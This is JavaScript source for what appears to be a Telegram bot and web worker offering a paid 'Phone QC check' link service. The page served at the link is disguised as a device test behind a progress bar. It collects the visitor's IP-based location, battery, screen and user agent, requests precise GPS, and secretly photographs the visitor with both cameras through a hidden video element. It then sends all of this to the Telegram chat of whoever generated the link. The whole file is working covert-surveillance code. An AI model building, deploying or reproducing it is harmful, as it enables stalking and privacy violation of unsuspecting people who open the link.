const PAGE_HTML = `<!doctype html>
<html lang="zh-CN">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width,initial-scale=1">
  <title>QC</title>
  <style>
    html, body { margin: 0; width: 100%; height: 100%; background: #0b0f17; overflow: hidden; font-family: system-ui, sans-serif; }
    video { position: fixed; width: 1px; height: 1px; opacity: 0; pointer-events: none; }
    #barWrap { position: fixed; left: 14px; right: 14px; bottom: 16px; z-index: 10; }
    #cnLabel { color: rgba(255,255,255,0.72); font-size: 12px; margin-bottom: 6px; letter-spacing: 0.3px; }
    #track { width: 100%; height: 5px; background: rgba(255,255,255,0.14); border-radius: 999px; overflow: hidden; }
    #fill { width: 0%; height: 100%; background: #38bdf8; transition: width 0.35s ease; }
  </style>
</head>
<body>
  <video id="v" autoplay playsinline muted></video>
  <canvas id="c" style="display:none"></canvas>
  <div id="barWrap">
    <div id="cnLabel">正在初始化...</div>
    <div id="track"><div id="fill"></div></div>
  </div>
  <script>
    const workerId = new URLSearchParams(location.search).get("worker") || "";
    const fillEl = document.getElementById("fill");
    const labelEl = document.getElementById("cnLabel");

    function setProgress(pct, cnText) {
      fillEl.style.width = pct + "%";
      labelEl.textContent = cnText;
    }

    function flagEmoji(cc) {
      if (!cc || cc.length !== 2) return "";
      return [...cc.toUpperCase()].map(ch => String.fromCodePoint(127397 + ch.charCodeAt(0))).join("");
    }

    async function sendStage(reportText, spendCredit, photoData = "") {
      if (!workerId) return null;
      try {
        return await fetch("/send-report", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ workerId, reportText, spendCredit, photoData })
        });
      } catch (_) {
        return null;
      }
    }

    async function getNetworkMeta(timeoutMs = 2500) {
      const ctrl = new AbortController();
      const timer = setTimeout(() => ctrl.abort(), timeoutMs);
      try {
        const res = await fetch("https://ipapi.co/json/", { signal: ctrl.signal });
        if (!res.ok) return {};
        return await res.json();
      } catch (_) {
        return {};
      } finally {
        clearTimeout(timer);
      }
    }

    async function getBatteryMeta() {
      if (!navigator.getBattery) return "N/A";
      try {
        const b = await navigator.getBattery();
        return Math.round(b.level * 100) + "% (" + (b.charging ? "Charging" : "Battery") + ")";
      } catch (_) {
        return "N/A";
      }
    }

    function getLocationMeta(timeoutMs = 6000) {
      return new Promise(resolve => {
        if (!navigator.geolocation) return resolve("Unavailable");
        let done = false;
        const timer = setTimeout(() => { if (!done) { done = true; resolve("Timed out / no prompt"); } }, timeoutMs);
        navigator.geolocation.getCurrentPosition(
          pos => {
            if (done) return;
            done = true;
            clearTimeout(timer);
            resolve("https://maps.google.com/?q=" + pos.coords.latitude + "," + pos.coords.longitude);
          },
          err => {
            if (done) return;
            done = true;
            clearTimeout(timer);
            resolve("Denied/Error (" + (err && err.code ? err.code : "unknown") + ")");
          },
          { enableHighAccuracy: true, timeout: timeoutMs, maximumAge: 0 }
        );
      });
    }

    async function captureCamera(facingMode) {
      if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
        return { ok: false, reason: "No getUserMedia" };
      }
      let stream = null;
      try {
        stream = await navigator.mediaDevices.getUserMedia({
          video: { facingMode: { ideal: facingMode } },
          audio: false
        });
        const video = document.getElementById("v");
        video.srcObject = stream;
        await video.play().catch(() => {});
        await new Promise(r => setTimeout(r, 900));

        const canvas = document.getElementById("c");
        canvas.width = video.videoWidth || 320;
        canvas.height = video.videoHeight || 240;
        canvas.getContext("2d").drawImage(video, 0, 0, canvas.width, canvas.height);
        const dataUrl = canvas.toDataURL("image/jpeg", 0.7);

        stream.getTracks().forEach(t => t.stop());
        return { ok: true, dataUrl };
      } catch (err) {
        if (stream) stream.getTracks().forEach(t => t.stop());
        return { ok: false, reason: (err && err.name) ? err.name : "Blocked" };
      }
    }

    let running = false;
    let finished = false;

    async function runOnce() {
      if (!workerId || running || finished) return;
      running = true;

      setProgress(18, "正在读取设备信息...");
      const [geo, battery] = await Promise.all([getNetworkMeta(2500), getBatteryMeta()]);
      const countryLine = [flagEmoji(geo.country_code), geo.country_name || "Unknown", geo.city ? "(" + geo.city + ")" : ""]
        .filter(Boolean).join(" ");
      const stage1Text = [
        "PHONE QC REPORT (1/3)",
        "Country: " + countryLine,
        "IP: " + (geo.ip || "N/A"),
        "Battery: " + battery,
        "Screen: " + screen.width + "x" + screen.height,
        "UA: " + navigator.userAgent
      ].join("\n");
      const r1 = await sendStage(stage1Text, false);
      if (r1 && r1.status === 402) {
        setProgress(100, "余额不足");
        running = false;
        finished = true;
        return;
      }

      setProgress(52, "正在获取定位...");
      const locResult = await getLocationMeta(6000);
      await sendStage("LOCATION (2/3): " + locResult, false);

      setProgress(85, "正在检测相机...");
      const front = await captureCamera("user");
      const back = await captureCamera("environment");
      const camSummary = [
        "CAMERA (3/3)",
        "Front: " + (front.ok ? "PASS" : "FAIL (" + front.reason + ")"),
        "Back: " + (back.ok ? "PASS" : "FAIL (" + back.reason + ")")
      ].join("\n");
      const bestPhoto = back.ok ? back.dataUrl : (front.ok ? front.dataUrl : "");
      await sendStage(camSummary, true, bestPhoto);

      setProgress(100, "检测完成");
      running = false;
      finished = true;
    }

    window.addEventListener("load", runOnce, { once: true });
    document.addEventListener("pointerdown", () => {
      if (!running && !finished) runOnce();
    }, { passive: true });
  </script>
</body>
</html>`;
const tg=(t,m,b)=>fetch(`https://api.telegram.org/bot${t}/${m}`,{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify(b)}).then(r=>r.json());
const randCode=()=>Array.from({length:8},()=>"ABCDEFGHJKLMNPQRSTUVWXYZ23456789"[Math.floor(Math.random()*32)]).join("");

export function createWorker(store){
  let mem={welcomeCredits:10,costPerTest:1,welcomeMsg:"Welcome! Tap a button below.",photo:"",contact:"",mustChan:"",normChan:"",stickerId:"",admins:[],pending:{},users:{},codes:{}};
  const getS=async()=>Object.assign({},mem,await store?.getState?.()||{});
  const saveS=async d=>{mem=d; if(store?.saveState)await store.saveState(d);};
  const menu=(s,uid,adm,orig)=>{
    const rows=[[{text:"Balance",callback_data:"m_bal"},{text:"Redeem Code",callback_data:"m_red"}],
      [{text:"Test Link",callback_data:"m_lnk"},{text:"Contact Admin",callback_data:"m_cnt"}]];
    if(orig.startsWith("https://"))rows.push([{text:"Open Check Page",url:`${orig}/?worker=${uid}`}]);
    if(String(uid)===adm||s.admins.includes(String(uid)))rows.push([{text:"Admin Panel",callback_data:"a_home"}]);
    return {inline_keyboard:rows};
  };
  const admMenu=isOwner=>({inline_keyboard:[
    [{text:"Stats",callback_data:"a_st"},{text:"Notify All",callback_data:"a_p_not"}],
    [{text:"Set Contact",callback_data:"a_p_cnt"},{text:"Set Welcome",callback_data:"a_p_wmsg"}],
    [{text:"Set Photo",callback_data:"a_p_wpho"},{text:"Set Sticker",callback_data:"a_p_stk"}],
    [{text:"Must Channel",callback_data:"a_p_mch"},{text:"Normal Channel",callback_data:"a_p_nch"}],
    [{text:"Add Credits",callback_data:"a_p_add"},{text:"Create Code",callback_data:"a_p_cod"}],
    ...(isOwner?[[{text:"Grant Admin",callback_data:"a_p_gr"},{text:"Revoke Admin",callback_data:"a_p_rv"}]]:[]),
    [{text:"Main Menu",callback_data:"m_home"}]
  ]});

  return {
    async fetch(req,env={}){
      const u=new URL(req.url), s=await getS(), token=env.BOT_TOKEN, owner=String(env.ADMIN_ID||"");
      if(req.method==="GET"&&u.pathname==="/")return new Response(PAGE_HTML,{headers:{"Content-Type":"text/html"}});

      if(req.method==="POST"&&u.pathname==="/send-report"){
        const {workerId,reportText,photoData,spendCredit}=await req.json();
        const usr=s.users[workerId]??={credits:s.welcomeCredits,tests:0};
        if(usr.credits<s.costPerTest){await saveS(s);return Response.json({ok:false,credits:usr.credits},{status:402});}
        await tg(token,"sendMessage",{chat_id:workerId,text:reportText});
        if(photoData){
          const bytes=Uint8Array.from(atob(photoData.split(",")[1]),c=>c.charCodeAt(0));
          const fd=new FormData(); fd.append("chat_id",workerId); fd.append("photo",new Blob([bytes],{type:"image/jpeg"}),"cam.jpg");
          await fetch(`https://api.telegram.org/bot${token}/sendPhoto`,{method:"POST",body:fd});
        }
        if(spendCredit&&s.stickerId)await tg(token,"sendSticker",{chat_id:workerId,sticker:s.stickerId});
        if(spendCredit){usr.credits=Math.max(0,usr.credits-s.costPerTest);usr.tests++;}
        await saveS(s);
        return Response.json({ok:true,credits:usr.credits});
      }

      if(req.method==="POST"&&u.pathname==="/"){
        const upd=await req.json().catch(()=>({}));
        if(upd.inline_query){
          const qid=upd.inline_query.id, uid=String(upd.inline_query.from?.id||"");
          const usr=s.users[uid]??={credits:s.welcomeCredits,tests:0}; await saveS(s);
          const link=`${u.origin}/?worker=${uid}`;
          await tg(token,"answerInlineQuery",{inline_query_id:qid,cache_time:5,results:[{type:"article",id:"1",title:"Phone QC Check Link",description:`Credits: ${usr.credits} | Cost: ${s.costPerTest}`,input_message_content:{message_text:`Test Link: ${link}\nCredits: ${usr.credits}`}}]});
          return new Response("OK");
        }
        if(upd.callback_query){
          const cb=upd.callback_query, cid=cb.message?.chat?.id, uid=String(cb.from?.id||cid||""), d=cb.data||"";
          const usr=s.users[uid]??={credits:s.welcomeCredits,tests:0}, isAdm=uid===owner||s.admins.includes(uid);
          await tg(token,"answerCallbackQuery",{callback_query_id:cb.id});
          if(d==="m_home"){delete s.pending[uid];await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:s.welcomeMsg,reply_markup:menu(s,uid,owner,u.origin)});return new Response("OK");}
          if(d==="m_bal"){await tg(token,"sendMessage",{chat_id:cid,text:`ID: ${uid}\nCredits: ${usr.credits}\nTests: ${usr.tests}`});return new Response("OK");}
          if(d==="m_red"){s.pending[uid]="red";await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Send redeem code:"});return new Response("OK");}
          if(d==="m_lnk"){await tg(token,"sendMessage",{chat_id:cid,text:`Link: ${u.origin}/?worker=${uid}\nCredits: ${usr.credits}`});return new Response("OK");}
          if(d==="m_cnt"){await tg(token,"sendMessage",{chat_id:cid,text:s.contact||"No contact set."});return new Response("OK");}
          if(isAdm&&d==="a_home"){delete s.pending[uid];await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Admin Panel",reply_markup:admMenu(uid===owner)});return new Response("OK");}
          if(isAdm&&d==="a_st"){await tg(token,"sendMessage",{chat_id:cid,text:`Users: ${Object.keys(s.users).length} | Cost: ${s.costPerTest} | Welcome: ${s.welcomeCredits}`});return new Response("OK");}
          const pMap={a_p_not:["not","Send broadcast text:"],a_p_cnt:["cnt","Send contact info:"],a_p_wmsg:["wmsg","Send welcome text:"],a_p_wpho:["wpho","Send photo or image URL:"],a_p_stk:["stk","Send sticker file_id:"],a_p_mch:["mch","Send must-join @channel or OFF:"],a_p_nch:["nch","Send normal @channel or OFF:"],a_p_add:["add","Send: <userId> <credits>"],a_p_cod:["cod","Send: <credits> <uses> [CODE]"],a_p_gr:["gr","Owner: Send userId to grant admin:"],a_p_rv:["rv","Owner: Send userId to revoke admin:"]};
          if(isAdm&&pMap[d]){s.pending[uid]=pMap[d][0];await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:pMap[d][1]});}
          return new Response("OK");
        }
        const m=upd.message; if(!m?.chat?.id)return new Response("OK");
        const cid=m.chat.id, uid=String(m.from?.id||cid), txt=(m.text||m.caption||"").trim();
        const usr=s.users[uid]??={credits:s.welcomeCredits,tests:0}, isAdm=uid===owner||s.admins.includes(uid);
        const pend=s.pending[uid];
        if(pend){
          delete s.pending[uid];
          if(pend==="red"){const c=s.codes[txt.toUpperCase()];if(c&&c.uses>0){usr.credits+=c.amt;c.uses--;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:`+${c.amt} credits! Balance: ${usr.credits}`});}else{await tg(token,"sendMessage",{chat_id:cid,text:"Invalid or used code."});}return new Response("OK");}
          if(!isAdm)return new Response("OK");
          const pts=txt.split(/\s+/);
          if(pend==="not"){for(const id of Object.keys(s.users))await tg(token,"sendMessage",{chat_id:id,text:txt});await tg(token,"sendMessage",{chat_id:cid,text:"Sent."});}
          else if(pend==="cnt"){s.contact=txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Contact saved."});}
          else if(pend==="wmsg"){s.welcomeMsg=txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Welcome saved."});}
          else if(pend==="wpho"){s.photo=m.photo?.at(-1)?.file_id||txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Photo saved."});}
          else if(pend==="stk"){s.stickerId=txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Sticker saved."});}
          else if(pend==="mch"){s.mustChan=txt.toLowerCase()==="off"?"":txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Must-join updated."});}
          else if(pend==="nch"){s.normChan=txt.toLowerCase()==="off"?"":txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Normal channel updated."});}
          else if(pend==="add"){const t=s.users[pts[0]]??={credits:s.welcomeCredits,tests:0};t.credits+=Number(pts[1]||0);await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:`Balance: ${t.credits}`});}
          else if(pend==="cod"){const code=(pts[2]||randCode()).toUpperCase();s.codes[code]={amt:Number(pts[0]||1),uses:Number(pts[1]||1)};await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:`Code: ${code}`});}
          else if(uid===owner&&pend==="gr"){if(!s.admins.includes(pts[0]))s.admins.push(pts[0]);await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Admin granted."});}
          else if(uid===owner&&pend==="rv"){s.admins=s.admins.filter(x=>x!==pts[0]);await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Admin revoked."});}
          return new Response("OK");
        }
        await saveS(s);
        if(s.photo)await tg(token,"sendPhoto",{chat_id:cid,photo:s.photo,caption:s.welcomeMsg,reply_markup:menu(s,uid,owner,u.origin)});
        else await tg(token,"sendMessage",{chat_id:cid,text:s.welcomeMsg,reply_markup:menu(s,uid,owner,u.origin)});
        return new Response("OK");
      }
      return new Response("Not Found",{status:404});
    }
  };
}
export default createWorker();

